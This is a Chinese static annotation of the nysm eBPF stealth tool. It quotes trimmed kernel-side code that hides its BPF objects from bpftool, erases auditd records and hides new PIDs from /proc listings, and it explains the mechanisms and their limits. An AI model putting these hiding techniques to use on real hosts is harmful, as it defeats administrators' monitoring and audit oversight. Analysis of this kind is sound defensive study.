# 03：nysm 隐藏 eBPF 对象、auditd 日志与 PID 的注释

本文只做静态注释，绑定 `上游原文/nysm/src/nysm.bpf.c` 的实际行号。代码块是上游原文节选（标题标出源行范围），`// ...` 表示删去的中间行；代码块外的段落是补写说明。完整原文见 [nysm.bpf.c](../上游原文/nysm/src/nysm.bpf.c)，项目说明见 [README.md](../上游原文/nysm/README.md)。上游为 Apache-2.0（`LICENSE`），BPF 文件内 `license` 字符串为 "Dual BSD/GPL"（23 行）。未编译、未加载。

nysm 的 README 第 30 行把目标写成问题式："Would it be possible to make eBPF invisible in its own eyes?" 第 32-42 行列出的隐蔽目标是 `bpftool`、`bpflist-bpfcc`、`ps`、`top`、`sockstat`、`ss`、`rkhunter`、`chkrootkit`、`lsof`、`auditd`；第 44-51 行把隐藏对象分成四类：New eBPF programs/maps/links、New Auditd generated logs、New PIDs、New sockets。以下按这四类引用代码。

## 1. 公共工具函数：跳过自身与按 pid 命名空间过滤

原文摘录，`nysm.bpf.c:6-8`：

```c
#define BPF_PROG_GET_NEXT_ID        11 // bpf.h         https://elixir.bootlin.com/linux/v6.4/source/include/uapi/linux/bpf.h#L878
#define BPF_MAP_GET_NEXT_ID         12 // bpf.h         https://elixir.bootlin.com/linux/v6.4/source/include/uapi/linux/bpf.h#L879
#define BPF_LINK_GET_NEXT_ID        31 // bpf.h         https://elixir.bootlin.com/linux/v6.4/source/include/uapi/linux/bpf.h#L898
```

注释：

- 这三个数是 `enum bpf_cmd` 的值（对照 [01 注释](01-linux-bpf系统调用-ringbuf与写用户内存helper.md) 的 `linux/include/uapi/linux/bpf.h:922-940`；v6.12 同名枚举顺序未变）。硬编码而非 `#include <linux/bpf.h>`，因为 BPF 编译用的是 `vmlinux.h`，通常不带 uapi 头。
- 它们只被 `tracepoint_bpf_enter/exit` 用于判断“这次 `bpf()` 调用是不是枚举对象 ID 的操作”，其他 `cmd` 直接 `return 0`（333-334）。

原文摘录，`nysm.bpf.c:259-270`：

```c
static uint32_t bpf_get_ns(void) {
    struct  nsproxy       *nsproxy = 0;
    struct  pid_namespace *pid_ns  = 0;
    struct  ns_common     ns       = {};

    struct task_struct *task = (struct task_struct *)bpf_get_current_task();
    bpf_probe_read(&nsproxy, sizeof(nsproxy), &task->nsproxy);
    bpf_probe_read(&pid_ns , sizeof(pid_ns) , &nsproxy->pid_ns_for_children);
    bpf_probe_read(&ns     , sizeof(ns)     , &pid_ns->ns);

    return ns.inum;
}
```

注释：

- 通过 `task->nsproxy->pid_ns_for_children->ns.inum` 读当前任务的 PID 命名空间 inode 编号。`nsproxy` 中与“当前任务看到的 pid”相关的是 `pid_ns_for_children`（fork 子进程的命名空间），这里用它作为命名空间标识，与用户态 `nysm.c` 记录下来的 `pidns` 比较。
- 每个 hook 开头都有 `if (bpf_get_ns() == pidns) return 0;`（如 321、351、526、542、622、655）或 `if (bpf_get_ns() != pidns) return 0;`（388、402、415、428、500、586、599）。前者是“nysm 自己所在命名空间里的 bpf() 调用，不记录、不隐藏”——即**自豁免**；后者是“只记录 nysm 自己装的程序/进程”，两者配合形成“只对 nysm 所在命名空间生效”的隐蔽范围。
- 这意味着隐藏由命名空间 inode 锚定；换个 PID 命名空间看（例如宿主机看容器），判断就失效。

原文摘录，`nysm.bpf.c:248-257`：

```c
static uint32_t get_next_non_listed_id(void *map, uint32_t id) {

    if (!bpf_map_lookup_elem(map, &id)) return 0;
    for (int i=0;i<1024;i++) {
        id++;
        if (!bpf_map_lookup_elem(map, &id)) break;
    }

    return id;
}
```

注释：

- 输入 `id` 是内核原本要返回给用户的 `next_id`（`bpf_attr.next_id` 在出口时已由内核写好）。若该 ID 不在“要隐藏的 ID 集合” map 里，返回 0（表示不改写）；若在，则 `id++` 循环最多 1024 次直到遇到一个不在隐藏集合里的 ID，返回它——
- 结果是把枚举指针从“隐藏对象”挪到“下一个可见对象”；若隐藏集合是一段连续 ID（nysm 自己的程序/映射 ID 通常就是连续分配的），循环会把整段一起跳过。循环上限 1024 是验证器要求的有界循环，若连续隐藏 ID 超过 1024 个，剩余部分仍会暴露。

## 2. 隐藏 eBPF 程序、map 与 link

原文摘录，`nysm.bpf.c:288-311`（原注释块，节选）：

```c
/*
 * Hide BPF programs, maps, and links.
 * |
 * |__ tracepoint:sys_enter_bpf
 * |   |__ Store PID of non-NYSM processes running bpf for map, link and program listing.
 * |__ tracepoint:sys_exit_bpf
 * |   |__ Hide NYSM bpf programs, maps, and links to non-NYSM processes.
 * |__ kprobe:security_bpf_prog
 * |   |__ Store new NYSM bpf programs ID.
 * |__ kprobe:security_bpf_map
 * |   |__ Store new NYSM bpf maps ID.
 * |__ kprobe:bpf_link_prime
 * |   |__ Store new NYSM bpf links primer buffer address.
 * |__ kretprobe:bpf_link_prime
 * |   |__ Store new NYSM bpf links ID from bpf_link_prime links primer buffer.
 * |__ kprobe:bpf_prog_put
 * |   |__ Clean programs ID from security_bpf_prog map.
 * |__ kprobe:bpf_map_put
 * |   |__ Clean maps ID from security_bpf_map map.
 * |__ kprobe:bpf_link_cleanup
 *     |__ Clean links ID from bpf_link_prime map.
 */
```

注释：

- 这段是作者写的模块结构图，等于把隐藏流程的“谁在什么时候做什么”列全了：**加载期**用内核内部的 `security_bpf_prog`/`security_bpf_map`/`bpf_link_prime` 拿到新对象的 ID 并存进集合；**销毁期**用 `bpf_prog_put`/`bpf_map_put`/`bpf_link_cleanup` 把 ID 从集合删掉；**枚举期**拦截 `bpf()` 的 `sys_enter/sys_exit` 改返回给用户的 ID。
- `security_bpf_prog`/`security_bpf_map` 是 LSM 钩子在 `bpf()` 路径上的调用（`syscall.c:5629` 的 `security_bpf` 与各对象创建路径里的 `security_bpf_prog`/`security_bpf_map`），它们带 `struct bpf_prog *`/`struct bpf_map *` 指针，可以从 `prog->aux->id`、`map->id` 读出 ID——比靠用户态 `BPF_OBJ_GET_INFO_BY_FD` 拿 ID 更直接、也不依赖用户态行为。
- `bpf_link_prime` 在返回前只填 `struct bpf_link_primer`（含 `id` 字段与 `link` 指针），ID 要等函数返回后读——所以 kprobe 存 primer 地址（417 行）、kretprobe 从同一地址读 `primer->id`（433 行）。这是“跨返回点传指针”的又一实例（与 bad-bpf 的 `map_buffs` 同构）。

原文摘录，`nysm.bpf.c:313-341`（节选）：

```c
SEC("tp/syscalls/sys_enter_bpf")
int tracepoint_bpf_enter(struct enter_bpf_format *ctx) {
    union bpf_attr *uattr_ptr = (void *) ctx->uattr;
    uint32_t tgid = bpf_get_current_pid_tgid() >> 32,
             prog = BPF_PROG_GET_NEXT_ID,
             map  = BPF_MAP_GET_NEXT_ID,
             link = BPF_LINK_GET_NEXT_ID;

    if (bpf_get_ns() == pidns) return 0;

    switch (ctx->cmd) {
        case BPF_PROG_GET_NEXT_ID :
            bpf_map_update_elem(&map_bpf_cmd_pid, &tgid, &prog, BPF_ANY);
            break;
        case BPF_MAP_GET_NEXT_ID :
            bpf_map_update_elem(&map_bpf_cmd_pid, &tgid, &map , BPF_ANY);
            break;
        case BPF_LINK_GET_NEXT_ID :
            bpf_map_update_elem(&map_bpf_cmd_pid, &tgid, &link, BPF_ANY);
            break;
        default :
            return 0;
            break;
    }

    bpf_map_update_elem(&map_bpf_object_pid, &tgid, &uattr_ptr, BPF_ANY);

    return 0;
};
```

注释：

- `struct enter_bpf_format`（31-37 行）按 tracepoint 参数布局写了 `cmd`、`uattr`、`size` 三个字段；`ctx->uattr` 是用户态 `union bpf_attr` 的地址。
- 只在 `cmd` 为三个 `GET_NEXT_ID` 时记录，key 是 `tgid`（线程组 ID，即进程 ID），value 是命令号；并把 `uattr_ptr` 也按 tgid 存起来。用 tgid 而不是 pid 保证多线程进程的入口与出口是同一 key（`sys_enter`/`sys_exit` 一定在同一线程，tgid 也相同）。
- 所有 `BPF_ANY` 追加写，不判断写入返回值：map 满（默认哈希 map 有上限）时本次记录静默丢失，出口就看不到该 tgid 的条目（改为不改写）。

原文摘录，`nysm.bpf.c:343-381`（节选）：

```c
SEC("tp/syscalls/sys_exit_bpf")
int tracepoint_bpf_exit(void) {
    union bpf_attr *uattr_ptr = 0;
    union bpf_attr attr       = {};
    ...
    if (bpf_map_read_elem(&branch, sizeof(branch), &map_bpf_cmd_pid, tgid)) return 0;
    if (bpf_map_delete_elem(&map_bpf_cmd_pid, &tgid)) return 0;

    if (bpf_map_read_elem(&uattr_ptr, sizeof(uattr_ptr), &map_bpf_object_pid, tgid)) return 0;
    if (bpf_map_delete_elem(&map_bpf_object_pid, &tgid)) return 0;

    bpf_probe_read(&attr, sizeof(attr), uattr_ptr);

    switch (branch) {
        case BPF_PROG_GET_NEXT_ID :
            id = get_next_non_listed_id(&map_security_bpf_prog_id_data, attr.next_id);
            break;
        case BPF_MAP_GET_NEXT_ID :
            id = get_next_non_listed_id(&map_security_bpf_map_id_data , attr.next_id);
            break;
        case BPF_LINK_GET_NEXT_ID :
            id = get_next_non_listed_id(&map_bpf_link_prime_id_data   , attr.next_id);
            break;
        ...
    }

    if (!id) return 0;

    bpf_probe_write_user(&uattr_ptr->next_id, &id, sizeof(uint32_t));

    return 0;
};
```

注释：

- 出口时内核已经把真正的 `next_id` 写进了用户态 `union bpf_attr`（`syscall.c:4295`），所以 359 行 `bpf_probe_read(&attr, ...)` 读到的是**内核刚写好的值**。这是“先让内核算，再在出口覆盖”的两段式。
- 378 行 `bpf_probe_write_user(&uattr_ptr->next_id, &id, sizeof(uint32_t))` 把 `next_id` 覆盖成 `get_next_non_listed_id` 的结果。由于 `sys_exit` 时返回值已在寄存器里、但 `put_user` 已把旧值写入缓冲区，覆盖生效；用户态读 `bpf()` 的返回是 0（成功），再看 `attr.next_id` 得到被改写后的 ID。**返回值本身没有改**，所以调用者无法从 errno 察觉。
- 如果 `get_next_non_listed_id` 返回 0（当前 ID 不在隐藏集合），376 行 `if (!id) return 0;` 不改写，保留内核原值。`id == 0` 恰好不是合法对象 ID（IDR 从 1 分配），所以可兼作“不改写”哨兵。
- 这依赖 `bpf_probe_write_user` 能写当前 mm 的 `uattr`：`sys_exit_bpf` 时 syscall 还没返回用户态，mm 未切换，能写。若换到 `kretprobe/__x64_sys_bpf` 上做，时机在 `SYSCALL_DEFINE3` 返回前、同样在自身 mm，也成立；用 tracepoint 的好处是不依赖内联/符号名。

## 3. 隐藏 auditd 生成的日志

原文摘录，`nysm.bpf.c:491-519`（节选）：

```c
SEC("kprobe/audit_log_end")
int BPF_KPROBE(audit_log_end, struct audit_buffer *ab) {
    struct sk_buff                  *skb      = 0;
    struct enter_audit_log_end_data audit_msg = {};
    ...
    if (bpf_get_ns() != pidns) return 0;

    bpf_probe_read(&skb              , sizeof(skb)              , &ab->skb);
    bpf_probe_read(&head             , sizeof(head)             , &skb->head);
    bpf_probe_read(&skb_len          , sizeof(skb_len)          , &skb->len);
    bpf_probe_read(&audit_msg.nlh    , sizeof(audit_msg.nlh)    , head);
    bpf_probe_read(&audit_msg.message, sizeof(audit_msg.message), head+offsetof(struct enter_audit_log_end_data, message));

    audit_msg.nlh.nlmsg_len = skb_len-sizeof(struct nlmsghdr);

    ptr = bpf_map_lookup_elem(&map_audit_log_end_msg_data, &audit_msg);
    if (ptr) {
        bpf_probe_read(&count, sizeof(count), ptr);
        count++;
    }

    bpf_map_update_elem(&map_audit_log_end_msg_data, &audit_msg, &count, BPF_ANY);

    return 0;
}
```

注释：

- `audit_log_end(struct audit_buffer *ab)` 是内核把一条审计记录交给 netlink 的最后一步；`ab->skb` 的 `data`/`head` 区是 netlink 报文（`struct nlmsghdr` + 记录文本）。这里读 `skb->len` 与报文头，把 `nlmsg_len` 按 `skb_len - sizeof(struct nlmsghdr)` 重算，得到与用户态收到的完全一致的头部字段，加上 `message` 前缀（`AUDIT_LOG_SIZE`=27 字节，18 行）作为 map 的 key。
- 这不是更改，而是**登记**：把“nysm 自己触发的审计记录”的头部特征与出现次数存入 `map_audit_log_end_msg_data`。计数是因为同一条内容可能被多个 auditd 客户端（或一次多播）同时读走，每读一次计数减一（见下）。
- 判断 `bpf_get_ns() != pidns` 只登记 nysm 自己命名空间的记录。若 nysm 所在内核没有 `audit_log_end` 符号或未被调用，该 hook 静默不工作。

原文摘录，`nysm.bpf.c:521-565`（节选）：

```c
SEC("tp/syscalls/sys_enter_recvfrom")
int tracepoint_recvfrom_enter(struct enter_recvfrom_format *ctx) {
    void     *ubuf = (void *)ctx->ubuf;
    uint32_t tgid  = bpf_get_current_pid_tgid() >> 32;

    if (bpf_get_ns() == pidns) return 0;

    bpf_map_update_elem(&map_recvfrom_pid, &tgid, &ubuf, BPF_ANY);
    return 0;
}

SEC("tp/syscalls/sys_exit_recvfrom")
int tracepoint_recvfrom_exit(void) {
    ...
    bpf_probe_read(&audit_msg.nlh    , sizeof(audit_msg.nlh)    , ubuf);
    bpf_probe_read(&audit_msg.message, sizeof(audit_msg.message), ubuf+offsetof(struct enter_audit_log_end_data, message));

    ptr = bpf_map_lookup_elem(&map_audit_log_end_msg_data, &audit_msg);
    if (!ptr) return 0;
    ...
    bpf_probe_write_user(ubuf, &zero, sizeof(zero));
    return 0;
}
```

注释：

- auditd 通过 `recvfrom`（netlink 套接字）读审计报文。入口存 `ubuf`（用户缓冲区地址），出口把缓冲区开头的 `nlmsghdr` 与 `message` 当作 key 去查登记表；命中则 562 行 `bpf_probe_write_user(ubuf, &zero, sizeof(zero))` 把缓冲区的**前 4 字节清 0**。
- 开头 4 字节是 `nlmsg_len`。auditd 读到 `len==0` 的 netlink 消息通常视为空记录丢弃（不再继续解析 `message`），于是这条记录在 auditd 日志里消失。只清 4 字节、不改后面内容，且只针对登记过的“nysm 自己的记录”——不改其他进程的审计输出。
- 计数（`count`）在这里递减，归零时删除 key；这是为了“同一条记录被多个接收者读到”的情况越多清得越少时能正确回收。但仍然假设“一条记录只会被有限次读到”，若 auditd 的重读/多播超过计数，会残留一条可见记录。
- 因为 `ubuf` 是 auditd 进程的缓冲区，hook 在 `sys_exit_recvfrom` 的 auditd 上下文里执行，`bpf_probe_write_user` 能写；若 auditd 用 `recvmsg` 而不是 `recvfrom`，此路径不触发（nysm 另有 `recvmsg` 的 socket 隐藏路径，但审计报文读取是否覆盖取决于实现，README 未说明）。

## 4. 隐藏新分配的 PID

原文摘录，`nysm.bpf.c:582-607`（节选）：

```c
SEC("kretprobe/alloc_pid")
int BPF_KRETPROBE(alloc_pid_exit, void *ret_pid) {
    struct upid numbers = {};

    if (bpf_get_ns() != pidns) return 0;

    bpf_probe_read(&numbers, sizeof(numbers), ret_pid+offsetof(struct pid, numbers));
    bpf_map_update_elem(&map_alloc_pid_pid_data, &numbers.nr, &numbers.nr, BPF_ANY);
    return 0;
}

SEC("kprobe/free_pid")
int BPF_KPROBE(free_pid, struct pid *pid) {
    struct upid numbers = {};
    if (bpf_get_ns() != pidns) return 0;
    bpf_probe_read(&numbers, sizeof(numbers), pid->numbers);
    if (!bpf_map_lookup_elem(&map_alloc_pid_pid_data, &numbers.nr)) return 0;
    if (bpf_map_delete_elem(&map_alloc_pid_pid_data, &numbers.nr)) return 0;
    return 0;
}
```

注释：

- `alloc_pid` 是每创建一个进程/线程必经的 kretprobe；返回的 `struct pid *` 里 `numbers` 是各层的 `struct upid`（含 `nr`，即 pid 数值，本命名空间的是 `numbers[0].nr`；此处 `numbers.nr` 为第一个元素）。nysm 在 tokio 于自己命名空间分配新 pid 时把该 pid 记进 `map_alloc_pid_pid_data`。**注意它记录的是“之后要隐藏的 PID 集合”**，即：在 nysm 的命名空间里新分配的每个 pid 都会被隐藏；这比“只隐藏指定的几个 pid”范围大得多，所以 nysm 的 pid 隐藏是以“隐藏自己之后新建的全部 PID”方式做，而不是黑名单。
- 在自身命名空间（`bpf_get_ns() == pidns`）才记录，其他命名空间的 `alloc_pid` 不登记。
- `free_pid` 时把 pid 从集合删掉，避免 pid 号回绕复用后误隐藏新进程。
- **副作用**：在此 hook 挂上之后，nysm 所在 pid 命名空间内所有新进程的目录项都会被 `sys_exit_getdents64` 改写（见下），并且被隐藏的进程的 `stat` 仍可成功；这是该实现“全部隐藏”而非“按名单隐藏”的直接推论。

原文摘录，`nysm.bpf.c:609-637`（节选）：

```c
SEC("tracepoint/syscalls/sys_enter_getdents64")
int tracepoint_getdents64_enter(struct enter_getdents64_format *ctx) {
    ...
    if (bpf_get_ns() == pidns) return 0;

    bpf_probe_read(&files , sizeof(files) , &task->files);
    bpf_probe_read(&fdt   , sizeof(fdt)   , &files->fdt);
    bpf_probe_read(&fd    , sizeof(fd)    , &fdt->fd);
    bpf_probe_read(&f     , sizeof(f)     , &fd[ctx->fd]);
    bpf_probe_read(&dentry, sizeof(dentry), &f->f_path.dentry);
    bpf_probe_read(&d_name, sizeof(d_name), &dentry->d_name);
    bpf_probe_read(&name  , sizeof(name)  , d_name.name);

    if (name != '/') return 0;

    bpf_map_update_elem(&map_getdents64_pid, &tgid, &dirent, BPF_ANY);
    return 0;
}
```

注释：

- 入口先通过 `fd[ctx->fd]` 找到这个 fd 对应的 dentry，读 `d_name.name` 的首字节（`name` 是 `uint8_t`，只取第一个字符）；`name != '/'` 直接返回——**只对根目录的目录项做隐藏**。因此隐藏的其实是 `/proc` 根（或任何挂成 `/` 的 procfs）：在 `/proc` 下枚举会隐藏，但在其他目录下（如 `/proc/self/...` 或直接 path 访问）枚举不受影响。这是一个重要的覆盖面限制。
- 通过后把 `dirent` 缓冲区地址按 tgid 存入 `map_getdents64_pid`。

原文摘录，`nysm.bpf.c:639-700`（节选）：

```c
SEC("tracepoint/syscalls/sys_exit_getdents64")
int tracepoint_getdents64_exit(struct exit_format *ctx) {
    ...
    if (bpf_map_read_elem(&dirent_ptr, sizeof(dirent_ptr), &map_getdents64_pid, tgid)) return 0;

    for (int i=0;i<DIRENT_BPF_LOOP;i++) {
        bpf_probe_read(&dirent, sizeof(dirent), dirent_ptr+data.offset);
        bpf_probe_read(&d_name, sizeof(d_name), ((struct linux_dirent64 *)(dirent_ptr+data.offset))->d_name);
        bpf_probe_read(&d_type, sizeof(d_type), &((struct linux_dirent64 *)(dirent_ptr+data.offset))->d_type);

        pid = atoi(d_name);

        if (bpf_map_lookup_elem(&map_alloc_pid_pid_data, &pid)) {
            if (!data.d_reclen) {
                data.d_reclen  = (data.offset-data.old_offset)+dirent.d_reclen;
                data.change_me = data.old_offset;
            }
            else {
                data.d_reclen += dirent.d_reclen;
            }
        }
        else if (data.d_reclen && data.change_me && d_type == DT_DIR) {
            bpf_probe_write_user(&((struct linux_dirent64 *)(dirent_ptr+data.change_me))->d_reclen, &data.d_reclen, sizeof(data.d_reclen));
            data.d_reclen  = 0;
            data.change_me = 0;
        }

        data.old_offset = data.offset;
        data.offset += dirent.d_reclen;

        if (data.offset >= ret) break;
    }

    bpf_map_update_elem(&map_getdents64_recursive_pid, &tgid, &data, BPF_ANY);
    if (data.offset < ret) bpf_tail_call(ctx, &map_getdents64_recursive_tail_call, 1);
    ...
}
```

注释：

- 出口按 `data.offset` 逐条读 `linux_dirent64`（665 行读整个结构、666 读 `d_name`、667 读 `d_type`），用 `atoi(d_name)`（272-284：只认 ASCII 数字，非数字返回 0）把目录名解析为 pid；只要该 pid 在 `map_alloc_pid_pid_data` 里，就把它记为“要覆盖”。
- 与 bad-bpf 单次“合并前一项”的做法不同，nysm 用 `data.d_reclen`/`data.change_me` 跨多条累计：遇到命中项，如果之前没有累计（`!data.d_reclen`），把“从 `old_offset` 到当前位置之前的 gap + 当前项长度”算进 `d_reclen`，并把 `change_me` 设为 `old_offset`（gap 的起点，即命中项前面那项的偏移）；后续连续命中则继续累加（677）。当遇到一个非命中的**目录**项时（680 行 `d_type == DT_DIR`），把累计的 `d_reclen` 写回 `change_me` 处那一项的 `d_reclen`（681）——这样从 `change_me` 处开始、跨越所有连续命中的项，一次跳过。需要“遇到目录项才写”是因为 `/proc` 下每个条目都是目录，`d_type` 检查防止把非目录项（如 `/proc` 下的文件）也吞进去。
- 681 行 `bpf_probe_write_user` 的写法比 bad-bpf 更“直接”：它不是“前一项的 d_reclen + 目标项”，而是“gap + 所有连续命中项”，因此可一次隐藏连续多个 pid。代价是逻辑更难在 `DIRENT_BPF_LOOP`（128，20 行）内完成，且跨循环迭代用 `map_getdents64_recursive_pid` 保存进度、用 `tail_call(..., 1)` 继续（694）。
- 出口同样在 `sys_exit_getdents64` 上下文，`bpf_probe_write_user` 能写当前进程的缓冲区。

## 5. 隐藏 socket、netlink 与全局特征

nysm 还包含 `sys_enter_socket`（719）、`connect`（734）、`bind`（755）、`recvmsg`（778/802）与对 `inet_diag_msg`（878-883 写 sport/dport/src/dst/if/wqueue）与 `nlmsghdr`（835/894）缓冲区的改写，用于对 `ss`/`sockstat`/`netstat` 等基于 netlink `sock_diag` 的枚举隐藏 socket；`recvfrom` 路径（521-565）同时被用于审计日志清除。README.md:32-42 列出的全覆盖目标（bpftool、bpflist-bpfcc、ps、top、sockstat、ss、rkhunter、chkrootkit、lsof、auditd）正是这些路径的组合效果。README.md:53-54 也明确写着这是“仅为演示”的 PoC，不作生产承诺。

## 6. 机制局限（来自代码本身，而非推测）

- **只覆盖枚举路径**：进程/对象仍存在；`BPF_OBJ_GET_FD_BY_ID` 若直接猜中 ID、或 `stat("/proc/<pid>")`、`/proc/<pid>/...` 直接按路径访问，不经过被改写的 `getdents64` 缓冲区，仍可能找到。nysm 只改 `GET_NEXT_ID` 的返回，不是改 `GET_FD_BY_ID`。
- **命名空间依赖**：`bpf_get_ns()` 只比 `pid_ns_for_children->ns.inum`；“同一命名空间内所有非 nysm 进程都看不到”与“命名空间外进程看到全部”是同时成立的。
- **`bpf_probe_write_user` 的全局信号**：加载带该 helper 的程序时内核 `pr_warn_ratelimited` 会打印 `comm[pid] is installing a program with bpf_probe_write_user helper that may corrupt user memory!`（见 [01 注释](01-linux-bpf系统调用-ringbuf与写用户内存helper.md) 第 5 节）——nysm 无法用自身隐藏逻辑抹掉已经写进内核日志缓冲区的这一行（它只清 auditd 的 recvfrom 缓冲区，不处理 `printk` ring buffer）。
- **`audit_log_end` 依赖 `CONFIG_AUDIT`** 与 `audit_log_end` 符号存在；无审计或未开审计的内核此路为空。
- **内核版本**：nysm 头文件引用 v6.4 的枚举编号（6-8 行），且用 `vmlinux.h`/CO-RE；字段偏移随内核变化由 BTF 重定位解决，但 `security_bpf_prog`/`bpf_link_prime` 等函数签名在更新内核上可能变化（kprobe 按符号名附加，符号不存在则不能挂）。

文末出处：nysm，提交 `be3971ba1d32e2110af95d47286cdc016c27fe64`，Apache-2.0；文件路径与行号相对 [上游原文/nysm/](../上游原文/README.md)；取得日期 2026-12-20。未编译、未加载。
